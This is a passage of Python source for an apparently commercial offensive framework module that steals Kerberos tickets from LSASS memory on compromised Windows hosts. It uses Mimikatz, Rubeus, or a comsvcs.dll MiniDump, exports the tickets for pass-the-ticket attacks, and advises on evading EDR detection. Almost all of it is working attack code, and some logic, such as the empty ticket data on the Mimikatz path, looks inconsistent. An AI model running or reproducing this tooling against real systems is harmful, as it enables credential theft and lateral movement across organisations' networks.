"""
winxploit.modules.credential.kerberos.ticket_extract - Ticket Extraction
==========================================================================

Extracts Kerberos tickets (TGT and TGS) from memory on a compromised
Windows host and exports them in ccache or kirbi format for later use
in pass-the-ticket, overpass-the-hash, or other Kerberos relay attacks.

**Mechanism**:

Kerberos tickets are cached in the LSASS process memory on Windows
systems.  This module extracts those tickets using one of several
methods:

1. **Mimikatz** -- ``sekurlsa::tickets /export`` command to dump all
   cached Kerberos tickets from LSASS memory.
2. **Rubeus** -- ``Rubeus.exe dump`` to enumerate and extract tickets
   with full metadata.
3. **LSASS dump** -- Create a minidump of the LSASS process, then parse
   tickets offline using pypykatz or mimikatz.

Extracted tickets can be converted between formats:

- **kirbi** (``.kirbi``) -- Native Mimikatz/Rubeus format, base64-encoded
  Kerberos ticket structure.  Used primarily on Windows.
- **ccache** (``.ccache``) -- MIT Kerberos credential cache format.  Used
  by Linux tools (Impacket, ``kinit``, ``klist``).

**OPSEC Considerations**:

- All extraction methods touch LSASS memory, which is heavily monitored
  by modern EDR solutions.
- Mimikatz is widely signatured; consider using Rubeus or LSASS dump
  with offline parsing for lower detection risk.
- LSASS dump creates a large file on disk (typically 30-150 MB) which
  must be transferred and then deleted.
- Windows Credential Guard (VBS) prevents ticket extraction from LSASS
  on modern Windows 10/11 Enterprise and Server 2019+ systems.
- PPL (Protected Process Light) on LSASS will block direct access unless
  the PPL protection is first bypassed.

**Prerequisites**:

- Local SYSTEM or Administrator access on the target host.
- SeDebugPrivilege for LSASS access.
- LSASS must not be protected by Credential Guard or PPL (or these
  protections must be bypassed first).

MITRE ATT&CK: T1558 (Steal or Forge Kerberos Tickets),
               T1558.001 (Golden Ticket -- if TGT is forged),
               T1003.001 (LSASS Memory -- for the dump method)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import os
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.defense_check import check_credential_guard
from winxploit.utils.locale import (
    parse_whoami_priv,
    parse_reg_query,
    sanitize_command_arg,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_EXTRACTION_METHODS = ["mimikatz", "rubeus", "lsass_dump"]

_OUTPUT_FORMATS = ["ccache", "kirbi", "both"]

# Mimikatz commands for ticket export
_MIMIKATZ_TICKET_CMD = (
    "privilege::debug "
    "sekurlsa::tickets /export "
    "exit"
)

# Rubeus dump command template
_RUBEUS_DUMP_CMD = "Rubeus.exe dump /nowrap"
_RUBEUS_DUMP_SERVICE_CMD = "Rubeus.exe dump /service:{service} /nowrap"

# kirbi file magic bytes (base64 of ASN.1 APPLICATION tag)
_KIRBI_MAGIC_B64 = "doI"

# Ticket type identifiers
_TICKET_TYPE_TGT = "TGT"
_TICKET_TYPE_TGS = "TGS"


class TicketExtractModule(BaseModule):
    """Extract Kerberos tickets (TGT/TGS) from LSASS memory and export
    to ccache or kirbi format for pass-the-ticket attacks.

    This module supports multiple extraction methods and automatic format
    conversion between kirbi (Windows) and ccache (Linux/Impacket) formats.

    Typical usage::

        use credential/kerberos/ticket_extract
        set SESSION 1
        set EXTRACT_METHOD rubeus
        set OUTPUT_FORMAT both
        set OUTPUT_DIR /tmp/tickets
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/kerberos/ticket_extract"
    description = (
        "Extract Kerberos tickets from LSASS memory and export as "
        "ccache/kirbi for pass-the-ticket attacks"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi, Mimikatz)",
        "Will Schroeder (@harmj0y, Rubeus)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/",
        "https://attack.mitre.org/techniques/T1558/001/",
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://github.com/gentilkiwi/mimikatz",
        "https://github.com/GhostPack/Rubeus",
        "https://github.com/skelsec/pypykatz",
    ]
    mitre_attack = ["T1558", "T1558.001", "T1003.001"]
    target_os = ["Windows"]
    required_privileges = ["SeDebugPrivilege", "SYSTEM or local Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "LSASS process memory access (OpenProcess with PROCESS_VM_READ)",
        "Tool execution (Mimikatz/Rubeus binary or PowerShell)",
        "Ticket files written to disk (.kirbi or .ccache)",
        "Minidump file creation (lsass_dump method only)",
        "Windows Security Event 4656 (Handle to LSASS)",
        "Windows Security Event 10 (Sysmon ProcessAccess to LSASS)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID for target host execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="EXTRACT_METHOD",
            description="Ticket extraction method to use",
            option_type=OptionType.ENUM,
            required=True,
            default="rubeus",
            choices=_EXTRACTION_METHODS,
        )
        self.register_option(
            name="OUTPUT_FORMAT",
            description="Ticket output format (ccache for Linux, kirbi for Windows)",
            option_type=OptionType.ENUM,
            required=True,
            default="both",
            choices=_OUTPUT_FORMATS,
        )
        self.register_option(
            name="OUTPUT_DIR",
            description="Local directory to save extracted tickets",
            option_type=OptionType.PATH,
            required=True,
            default="/tmp/tickets",
        )
        self.register_option(
            name="TARGET_SERVICE",
            description="Filter tickets by service name (e.g. krbtgt, cifs, http)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="MIMIKATZ_PATH",
            description="Path to mimikatz binary on target (for mimikatz method)",
            option_type=OptionType.PATH,
            required=False,
            default="mimikatz.exe",
        )
        self.register_option(
            name="RUBEUS_PATH",
            description="Path to Rubeus binary on target (for rubeus method)",
            option_type=OptionType.PATH,
            required=False,
            default="Rubeus.exe",
        )
        self.register_option(
            name="LSASS_DUMP_PATH",
            description="Remote path for LSASS minidump (for lsass_dump method)",
            option_type=OptionType.PATH,
            required=False,
            default="C:\\Windows\\Temp\\debug.dmp",
        )
        self.register_option(
            name="CLEANUP_DUMP",
            description="Delete the LSASS dump file after extraction (lsass_dump only)",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify prerequisites for ticket extraction.

        Checks:
        1. Current user context (SYSTEM or Administrator).
        2. SeDebugPrivilege availability.
        3. LSASS process accessibility.
        4. Credential Guard / PPL status.
        5. Availability of the selected extraction tool.
        """
        method = self.get_option("EXTRACT_METHOD")
        details_parts: list[str] = []
        requirements: list[str] = []

        # Check user context
        try:
            stdout, _, rc = await self._exec(session, "whoami")
            if rc == 0 and stdout.strip():
                user_context = stdout.strip()
                details_parts.append(f"Running as: {user_context}")

                is_system = "nt authority\\system" in user_context.lower()
                if is_system:
                    details_parts.append("SYSTEM context confirmed")
            else:
                details_parts.append("Could not determine user context")
        except Exception:
            details_parts.append("Failed to check user context")

        # Check SeDebugPrivilege
        has_debug = await self._check_sedebug_privilege(session)
        if has_debug is True:
            details_parts.append("SeDebugPrivilege is Enabled")
        elif has_debug is False:
            requirements.append("SeDebugPrivilege is not enabled")
        else:
            details_parts.append("Could not verify SeDebugPrivilege")

        # Check for Credential Guard
        cred_guard = await self._check_credential_guard(session)
        if cred_guard is True:
            requirements.append(
                "Credential Guard is enabled -- ticket extraction from "
                "LSASS will be blocked"
            )
        elif cred_guard is False:
            details_parts.append("Credential Guard is not active")
        else:
            details_parts.append("Credential Guard status unknown")

        # Check for LSASS PPL
        lsass_ppl = await self._check_lsass_ppl(session)
        if lsass_ppl is True:
            requirements.append(
                "LSASS is running as Protected Process Light (PPL) -- "
                "direct memory access will be blocked"
            )
        elif lsass_ppl is False:
            details_parts.append("LSASS PPL is not active")
        else:
            details_parts.append("LSASS PPL status unknown")

        # Check extraction tool availability
        tool_ok = await self._check_tool_availability(session, method)
        if tool_ok:
            details_parts.append(f"Extraction tool ({method}) is available")
        else:
            requirements.append(
                f"Extraction tool ({method}) not found on target"
            )

        # Check LSASS process exists and is accessible
        lsass_pid = await self._get_lsass_pid(session)
        if lsass_pid:
            details_parts.append(f"LSASS process found (PID {lsass_pid})")
        else:
            details_parts.append("Could not locate LSASS process")

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details="; ".join(details_parts),
                requirements=requirements,
            )

        confidence = 0.9 if has_debug and not cred_guard else 0.6
        return CheckResult.likely_vulnerable(
            confidence=confidence,
            details="; ".join(details_parts),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ticket extraction from LSASS memory."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []
        tickets: list[dict[str, Any]] = []

        method = self.get_option("EXTRACT_METHOD")
        output_format = self.get_option("OUTPUT_FORMAT")
        output_dir = self.get_option("OUTPUT_DIR")
        target_service = self.get_option("TARGET_SERVICE")

        output_lines.append("=" * 72)
        output_lines.append("  Kerberos Ticket Extraction")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Method:         {method}")
        output_lines.append(f"  Output format:  {output_format}")
        output_lines.append(f"  Output dir:     {output_dir}")
        if target_service:
            output_lines.append(f"  Service filter: {target_service}")
        output_lines.append("")

        # Ensure output directory exists
        self._ensure_directory(output_dir)

        try:
            # ------------------------------------------------------------------
            # Step 1: Choose and validate extraction method
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 1: Preparing {method} extraction ...")

            tool_ok = await self._check_tool_availability(session, method)
            if not tool_ok:
                return ModuleResult.failure(
                    error=f"Extraction tool ({method}) not available on target",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+]   {method} tool is available")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Execute extraction
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 2: Extracting tickets via {method} ...")

            raw_tickets: list[dict[str, Any]] = []

            if method == "mimikatz":
                raw_tickets = await self._extract_via_mimikatz(
                    session, target_service,
                )
            elif method == "rubeus":
                raw_tickets = await self._extract_via_rubeus(
                    session, target_service,
                )
            elif method == "lsass_dump":
                raw_tickets = await self._extract_via_lsass_dump(
                    session, target_service, artifacts,
                )

            if not raw_tickets:
                return ModuleResult.failure(
                    error=f"No tickets extracted via {method}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+]   Extracted {len(raw_tickets)} raw ticket(s)"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Parse and classify tickets
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Parsing ticket data ...")

            for raw in raw_tickets:
                ticket = self._classify_ticket(raw)
                tickets.append(ticket)

            tgt_count = sum(1 for t in tickets if t["type"] == _TICKET_TYPE_TGT)
            tgs_count = sum(1 for t in tickets if t["type"] == _TICKET_TYPE_TGS)

            output_lines.append(f"[+]   TGT tickets: {tgt_count}")
            output_lines.append(f"[+]   TGS tickets: {tgs_count}")
            output_lines.append("")

            # Display ticket table
            output_lines.append("  {:<5} {:<20} {:<30} {:<20} {}".format(
                "TYPE", "CLIENT", "SERVICE", "REALM", "EXPIRY"
            ))
            output_lines.append("  " + "-" * 100)

            for ticket in tickets:
                output_lines.append("  {:<5} {:<20} {:<30} {:<20} {}".format(
                    ticket.get("type", "?"),
                    self._truncate(ticket.get("client", "?"), 18),
                    self._truncate(ticket.get("service", "?"), 28),
                    self._truncate(ticket.get("realm", "?"), 18),
                    ticket.get("expiry", "N/A"),
                ))
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 4: Convert to requested format
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 4: Converting tickets to {output_format} format ...")

            saved_files: list[str] = []

            for i, ticket in enumerate(tickets):
                ticket_type = ticket.get("type", "unknown")
                client = ticket.get("client", "unknown")
                service = ticket.get("service", "unknown")
                b64_data = ticket.get("b64_data", "")

                if not b64_data:
                    output_lines.append(
                        f"[-]   Skipping ticket {i + 1}: no data"
                    )
                    continue

                # Generate descriptive filename
                safe_client = re.sub(r'[^\w.-]', '_', client)
                safe_service = re.sub(r'[^\w.-]', '_', service)
                base_name = f"{ticket_type}_{safe_client}_{safe_service}_{i + 1}"

                # Save in requested formats
                if output_format in ("kirbi", "both"):
                    kirbi_path = os.path.join(output_dir, f"{base_name}.kirbi")
                    kirbi_ok = self._save_kirbi(kirbi_path, b64_data)
                    if kirbi_ok:
                        saved_files.append(kirbi_path)
                        artifacts.append(Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=kirbi_path,
                            action=ArtifactAction.CREATED,
                            description=f"{ticket_type} ticket for {client} -> {service}",
                        ))

                if output_format in ("ccache", "both"):
                    ccache_path = os.path.join(output_dir, f"{base_name}.ccache")
                    ccache_ok = self._save_ccache(ccache_path, b64_data, ticket)
                    if ccache_ok:
                        saved_files.append(ccache_path)
                        artifacts.append(Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=ccache_path,
                            action=ArtifactAction.CREATED,
                            description=f"{ticket_type} ccache for {client} -> {service}",
                        ))

                # Record as credential
                credentials.append(CredentialInfo(
                    cred_type="kerberos_ticket",
                    domain=ticket.get("realm", ""),
                    username=client,
                    value=f"{ticket_type}:{service}:{b64_data[:64]}...",
                    source=f"Ticket extraction via {method}",
                ))

            output_lines.append(f"[+]   Saved {len(saved_files)} ticket file(s)")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 5: Save tickets with descriptive names
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 5: Saved ticket files:")
            for path in saved_files:
                output_lines.append(f"  - {path}")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("=" * 72)
            output_lines.append("  TICKET EXTRACTION RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Extraction method:    {method}")
            output_lines.append(f"  Total tickets found:  {len(tickets)}")
            output_lines.append(f"  TGT tickets:          {tgt_count}")
            output_lines.append(f"  TGS tickets:          {tgs_count}")
            output_lines.append(f"  Files saved:          {len(saved_files)}")
            output_lines.append(f"  Output directory:     {output_dir}")
            output_lines.append("")
            output_lines.append("  Usage tips:")
            output_lines.append("    Pass-the-ticket with Impacket (ccache):")
            output_lines.append(f"      export KRB5CCNAME={output_dir}/<ticket>.ccache")
            output_lines.append("      psexec.py -k -no-pass domain/user@target")
            output_lines.append("")
            output_lines.append("    Pass-the-ticket with Mimikatz (kirbi):")
            output_lines.append(
                f"      kerberos::ptt {output_dir}/<ticket>.kirbi"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Ticket extraction failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "method": method,
                "total_tickets": len(tickets),
                "tgt_count": tgt_count,
                "tgs_count": tgs_count,
                "saved_files": saved_files,
                "output_dir": output_dir,
                "tickets": [
                    {
                        "type": t["type"],
                        "client": t.get("client"),
                        "service": t.get("service"),
                        "realm": t.get("realm"),
                        "expiry": t.get("expiry"),
                        "etype": t.get("etype"),
                    }
                    for t in tickets
                ],
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558", "T1003.001"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "ad/kerberos/golden_ticket",
                "ad/kerberos/silver_ticket",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- command execution
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    # ======================================================================
    # Internal helpers -- prerequisite checks
    # ======================================================================

    async def _check_sedebug_privilege(self, session: Any) -> bool | None:
        """Check if SeDebugPrivilege is enabled in the current token.

        Uses locale-aware parsing to handle non-English Windows.
        """
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return None
            privileges = parse_whoami_priv(stdout)
            for priv in privileges:
                if priv.name == "SeDebugPrivilege":
                    return priv.enabled
            return False
        except Exception:
            return None

    async def _check_credential_guard(self, session: Any) -> bool | None:
        """Check if Windows Credential Guard (VBS) is active.

        Uses the comprehensive ``check_credential_guard`` utility from
        ``defense_check`` which checks both WMI and registry.
        """
        try:
            cred_guard, _ = await check_credential_guard(session)
            return cred_guard
        except Exception:
            return None

    async def _check_lsass_ppl(self, session: Any) -> bool | None:
        """Check if LSASS is running as Protected Process Light.

        Queries the RunAsPPL registry value under
        ``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa`` using the
        locale-aware ``parse_reg_query`` helper.
        """
        try:
            stdout, _, rc = await self._exec(
                session,
                "reg query "
                "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa "
                "/v RunAsPPL 2>nul",
            )
            if rc == 0 and stdout:
                reg_values = parse_reg_query(stdout)
                for rv in reg_values:
                    if rv.name.lower() == "runasppl":
                        try:
                            val = int(rv.data.strip(), 0)
                            return val == 1
                        except ValueError:
                            return False
            return False
        except Exception:
            return None

    async def _check_tool_availability(
        self, session: Any, method: str
    ) -> bool:
        """Check if the extraction tool is available on the target."""
        if method == "mimikatz":
            mimi_path = self.get_option("MIMIKATZ_PATH")
            safe_path = sanitize_command_arg(mimi_path)
            stdout, _, rc = await self._exec(
                session, f'where "{safe_path}" 2>nul || dir /b "{safe_path}" 2>nul',
            )
            return rc == 0 and bool(stdout.strip())

        elif method == "rubeus":
            rubeus_path = self.get_option("RUBEUS_PATH")
            safe_path = sanitize_command_arg(rubeus_path)
            stdout, _, rc = await self._exec(
                session, f'where "{safe_path}" 2>nul || dir /b "{safe_path}" 2>nul',
            )
            return rc == 0 and bool(stdout.strip())

        elif method == "lsass_dump":
            # For LSASS dump, we need comsvcs.dll (always present) or procdump
            stdout, _, rc = await self._exec(
                session, "dir /b C:\\Windows\\System32\\comsvcs.dll 2>nul",
            )
            return rc == 0 and bool(stdout.strip())

        return False

    async def _get_lsass_pid(self, session: Any) -> int | None:
        """Return the PID of the LSASS process, or ``None``."""
        try:
            stdout, _, rc = await self._exec(
                session,
                'tasklist /fi "IMAGENAME eq lsass.exe" /fo csv /nh',
            )
            if rc == 0 and stdout:
                for line in stdout.splitlines():
                    parts = [p.strip('"') for p in line.split('","')]
                    if len(parts) >= 2 and "lsass" in parts[0].lower():
                        return int(parts[1])
            return None
        except Exception:
            return None

    # ======================================================================
    # Internal helpers -- extraction methods
    # ======================================================================

    async def _extract_via_mimikatz(
        self,
        session: Any,
        target_service: str | None,
    ) -> list[dict[str, Any]]:
        """Extract tickets using Mimikatz ``sekurlsa::tickets /export``.

        Returns a list of raw ticket dicts with keys:
        ``client``, ``service``, ``realm``, ``expiry``, ``b64_data``, ``etype``.
        """
        mimi_path = self.get_option("MIMIKATZ_PATH")
        safe_mimi = sanitize_command_arg(mimi_path)

        # Build command
        cmd = f'"{safe_mimi}" "privilege::debug" "sekurlsa::tickets /export" "exit"'

        stdout, stderr, rc = await self._exec(session, cmd)
        if rc != 0 and not stdout:
            return []

        return self._parse_mimikatz_tickets(stdout, target_service)

    def _parse_mimikatz_tickets(
        self, output: str, target_service: str | None
    ) -> list[dict[str, Any]]:
        """Parse Mimikatz ticket export output.

        Mimikatz outputs ticket information in blocks like::

            Group 0 - Ticket Granting Ticket
              [0] Start/End/MaxRenew: ...
                  Server Name       : krbtgt/CORP.LOCAL @ CORP.LOCAL
                  Client Name       : jsmith @ CORP.LOCAL
                  Flags 40e10000    : ...
                  * Saved to file   : [0;3e7]-0-0-40e10000-jsmith@krbtgt-CORP.LOCAL.kirbi
        """
        tickets: list[dict[str, Any]] = []
        current_ticket: dict[str, Any] = {}

        for line in output.splitlines():
            stripped = line.strip()

            # Server Name
            match = re.match(r'Server Name\s*:\s*(.+?)(?:\s*@\s*(.+))?$', stripped)
            if match:
                current_ticket["service"] = match.group(1).strip()
                if match.group(2):
                    current_ticket["realm"] = match.group(2).strip()

            # Client Name
            match = re.match(r'Client Name\s*:\s*(.+?)(?:\s*@\s*(.+))?$', stripped)
            if match:
                current_ticket["client"] = match.group(1).strip()
                if match.group(2) and "realm" not in current_ticket:
                    current_ticket["realm"] = match.group(2).strip()

            # Start/End dates
            match = re.match(r'Start/End/MaxRenew:\s*(.+)', stripped)
            if match:
                dates = match.group(1).strip()
                parts = dates.split(";")
                if len(parts) >= 2:
                    current_ticket["expiry"] = parts[1].strip()

            # Encryption type
            match = re.match(r'Encryption\s*:\s*(\S+)', stripped, re.IGNORECASE)
            if match:
                current_ticket["etype"] = match.group(1)

            # Saved to file -- this indicates end of a ticket block
            match = re.match(r'\*\s*Saved to file\s*:\s*(.+)', stripped)
            if match:
                kirbi_file = match.group(1).strip()
                current_ticket["kirbi_file"] = kirbi_file

                # Apply service filter
                if target_service:
                    service = current_ticket.get("service", "")
                    if target_service.lower() not in service.lower():
                        current_ticket = {}
                        continue

                # Read the kirbi file from target to get b64 data
                current_ticket["b64_data"] = ""  # Will be populated later
                current_ticket.setdefault("type", "unknown")

                if current_ticket.get("service") and current_ticket.get("client"):
                    tickets.append(dict(current_ticket))
                current_ticket = {}

            # Detect TGT vs TGS from group header
            if "Ticket Granting Ticket" in stripped:
                current_ticket["type"] = _TICKET_TYPE_TGT
            elif "Ticket Granting Service" in stripped or "Client Ticket" in stripped:
                current_ticket["type"] = _TICKET_TYPE_TGS

        return tickets

    async def _extract_via_rubeus(
        self,
        session: Any,
        target_service: str | None,
    ) -> list[dict[str, Any]]:
        """Extract tickets using Rubeus ``dump`` command.

        Returns a list of raw ticket dicts.
        """
        rubeus_path = self.get_option("RUBEUS_PATH")
        safe_rubeus = sanitize_command_arg(rubeus_path)

        if target_service:
            safe_service = sanitize_command_arg(target_service)
            cmd = f'"{safe_rubeus}" dump /service:{safe_service} /nowrap'
        else:
            cmd = f'"{safe_rubeus}" dump /nowrap'

        stdout, stderr, rc = await self._exec(session, cmd)
        if rc != 0 and not stdout:
            return []

        return self._parse_rubeus_tickets(stdout, target_service)

    def _parse_rubeus_tickets(
        self, output: str, target_service: str | None
    ) -> list[dict[str, Any]]:
        """Parse Rubeus dump output into ticket dicts.

        Rubeus outputs ticket information in blocks like::

            UserName                 : jsmith
            Domain                   : CORP.LOCAL
            LogonId                  : 0x3e7
            UserSID                  : S-1-5-21-...
            AuthenticationPackage    : Kerberos
            LogonType                : Interactive
            ...
              ServiceName              : krbtgt/CORP.LOCAL
              ServiceRealm             : CORP.LOCAL
              UserName                 : jsmith
              UserRealm                : CORP.LOCAL
              StartTime                : 1/15/2026 8:00:00 AM
              EndTime                  : 1/15/2026 6:00:00 PM
              RenewTill                : 1/22/2026 8:00:00 AM
              Flags                    : name_canonicalize, pre_authent, ...
              KeyType                  : rc4_hmac
              Base64EncodedTicket      : doIFqDCC...
        """
        tickets: list[dict[str, Any]] = []
        current_ticket: dict[str, Any] = {}
        in_ticket = False

        for line in output.splitlines():
            stripped = line.strip()

            # ServiceName indicates start of a ticket
            match = re.match(r'ServiceName\s*:\s*(.+)', stripped)
            if match:
                if current_ticket.get("b64_data"):
                    tickets.append(dict(current_ticket))
                current_ticket = {"service": match.group(1).strip()}
                in_ticket = True
                continue

            if not in_ticket:
                continue

            # ServiceRealm
            match = re.match(r'ServiceRealm\s*:\s*(.+)', stripped)
            if match:
                current_ticket["realm"] = match.group(1).strip()

            # UserName (within ticket block)
            match = re.match(r'UserName\s*:\s*(.+)', stripped)
            if match:
                current_ticket["client"] = match.group(1).strip()

            # UserRealm
            match = re.match(r'UserRealm\s*:\s*(.+)', stripped)
            if match:
                current_ticket.setdefault("realm", match.group(1).strip())

            # EndTime
            match = re.match(r'EndTime\s*:\s*(.+)', stripped)
            if match:
                current_ticket["expiry"] = match.group(1).strip()

            # KeyType
            match = re.match(r'KeyType\s*:\s*(.+)', stripped)
            if match:
                current_ticket["etype"] = match.group(1).strip()

            # Base64EncodedTicket
            match = re.match(r'Base64EncodedTicket\s*:\s*(.+)', stripped)
            if match:
                b64 = match.group(1).strip()
                if b64 and b64 != "":
                    current_ticket["b64_data"] = b64

        # Don't forget the last ticket
        if current_ticket.get("b64_data"):
            tickets.append(current_ticket)

        # Apply service filter if needed
        if target_service:
            tickets = [
                t for t in tickets
                if target_service.lower() in t.get("service", "").lower()
            ]

        return tickets

    async def _extract_via_lsass_dump(
        self,
        session: Any,
        target_service: str | None,
        artifacts: list[Artifact],
    ) -> list[dict[str, Any]]:
        """Extract tickets by dumping LSASS memory and parsing offline.

        Steps:
        1. Create LSASS minidump using comsvcs.dll.
        2. Download the dump file.
        3. Parse tickets using pypykatz.
        4. Optionally clean up the dump file.
        """
        dump_path = self.get_option("LSASS_DUMP_PATH")
        cleanup_dump = self.get_option("CLEANUP_DUMP")

        # Step 1: Get LSASS PID
        lsass_pid = await self._get_lsass_pid(session)
        if not lsass_pid:
            return []

        # Step 2: Create minidump using comsvcs.dll
        safe_dump_path = sanitize_command_arg(dump_path)
        dump_cmd = (
            f'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump '
            f'{lsass_pid} "{safe_dump_path}" full'
        )

        stdout, stderr, rc = await self._exec(session, dump_cmd)

        # Verify dump was created
        check_stdout, _, check_rc = await self._exec(
            session, f'dir /b "{dump_path}" 2>nul',
        )
        if check_rc != 0 or not check_stdout.strip():
            return []

        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=dump_path,
            action=ArtifactAction.CREATED,
            description="LSASS memory dump for ticket extraction",
            cleanup_command=f'del /f "{dump_path}"',
        ))

        # Step 3: Download and parse with pypykatz
        local_dump = os.path.join(
            self.get_option("OUTPUT_DIR"), "lsass.dmp"
        )
        download_ok = await session.download(dump_path, local_dump)

        tickets: list[dict[str, Any]] = []

        if download_ok:
            tickets = await self._parse_dump_with_pypykatz(
                session, local_dump, target_service,
            )

        # Step 4: Cleanup dump on target
        if cleanup_dump:
            await self._exec(session, f'del /f "{dump_path}"')

        return tickets

    async def _parse_dump_with_pypykatz(
        self,
        session: Any,
        dump_path: str,
        target_service: str | None,
    ) -> list[dict[str, Any]]:
        """Parse an LSASS minidump file using pypykatz to extract tickets."""
        cmd = f"pypykatz lsa minidump {dump_path} -k kerberos"

        stdout, stderr, rc = await self._exec(session, cmd)
        if rc != 0 and not stdout:
            return []

        return self._parse_pypykatz_kerberos_output(stdout, target_service)

    def _parse_pypykatz_kerberos_output(
        self, output: str, target_service: str | None
    ) -> list[dict[str, Any]]:
        """Parse pypykatz Kerberos ticket output."""
        tickets: list[dict[str, Any]] = []
        current: dict[str, Any] = {}

        for line in output.splitlines():
            stripped = line.strip()

            match = re.match(r'ServiceName\s*:\s*(.+)', stripped, re.IGNORECASE)
            if match:
                if current.get("b64_data"):
                    tickets.append(dict(current))
                current = {"service": match.group(1).strip()}

            match = re.match(r'(?:Client|UserName)\s*:\s*(.+)', stripped, re.IGNORECASE)
            if match and "client" not in current:
                current["client"] = match.group(1).strip()

            match = re.match(r'(?:Domain|Realm)\s*:\s*(.+)', stripped, re.IGNORECASE)
            if match:
                current.setdefault("realm", match.group(1).strip())

            match = re.match(r'EndTime\s*:\s*(.+)', stripped, re.IGNORECASE)
            if match:
                current["expiry"] = match.group(1).strip()

            match = re.match(r'(?:TicketData|Base64)\s*:\s*(.+)', stripped, re.IGNORECASE)
            if match:
                b64 = match.group(1).strip()
                if b64:
                    current["b64_data"] = b64

        if current.get("b64_data"):
            tickets.append(current)

        if target_service:
            tickets = [
                t for t in tickets
                if target_service.lower() in t.get("service", "").lower()
            ]

        return tickets

    # ======================================================================
    # Internal helpers -- ticket classification and conversion
    # ======================================================================

    @staticmethod
    def _classify_ticket(raw: dict[str, Any]) -> dict[str, Any]:
        """Classify a raw ticket as TGT or TGS based on service name.

        A ticket is a TGT if the service is ``krbtgt/<realm>``.
        """
        ticket = dict(raw)
        service = ticket.get("service", "").lower()

        if "krbtgt" in service:
            ticket["type"] = _TICKET_TYPE_TGT
        else:
            ticket.setdefault("type", _TICKET_TYPE_TGS)

        # Ensure all expected keys exist
        ticket.setdefault("client", "unknown")
        ticket.setdefault("service", "unknown")
        ticket.setdefault("realm", "unknown")
        ticket.setdefault("expiry", "N/A")
        ticket.setdefault("etype", "unknown")
        ticket.setdefault("b64_data", "")

        return ticket

    # ======================================================================
    # Internal helpers -- format conversion
    # ======================================================================

    @staticmethod
    def _save_kirbi(path: str, b64_data: str) -> bool:
        """Save a base64-encoded ticket as a ``.kirbi`` file.

        The kirbi format is simply the raw ASN.1 DER-encoded Kerberos
        ticket structure.
        """
        try:
            raw = base64.b64decode(b64_data)
            with open(path, "wb") as fh:
                fh.write(raw)
            return True
        except Exception:
            return False

    @staticmethod
    def _save_ccache(
        path: str, b64_data: str, ticket: dict[str, Any]
    ) -> bool:
        """Save a ticket as a ``.ccache`` (MIT Kerberos credential cache) file.

        The ccache file format consists of:
        - File format version header (0x0504)
        - Default principal
        - Credential entries with ticket data

        For simplicity, this writes a minimal ccache containing a single
        credential entry.  Full conversion is handled by the ticketConverter
        utility when available.
        """
        try:
            raw_ticket = base64.b64decode(b64_data)
            client = ticket.get("client", "unknown")
            realm = ticket.get("realm", "UNKNOWN")
            service = ticket.get("service", "krbtgt/UNKNOWN")

            # Build minimal ccache structure
            # Version: 0x0504 (file format version 4)
            ccache_data = bytearray()

            # File format version
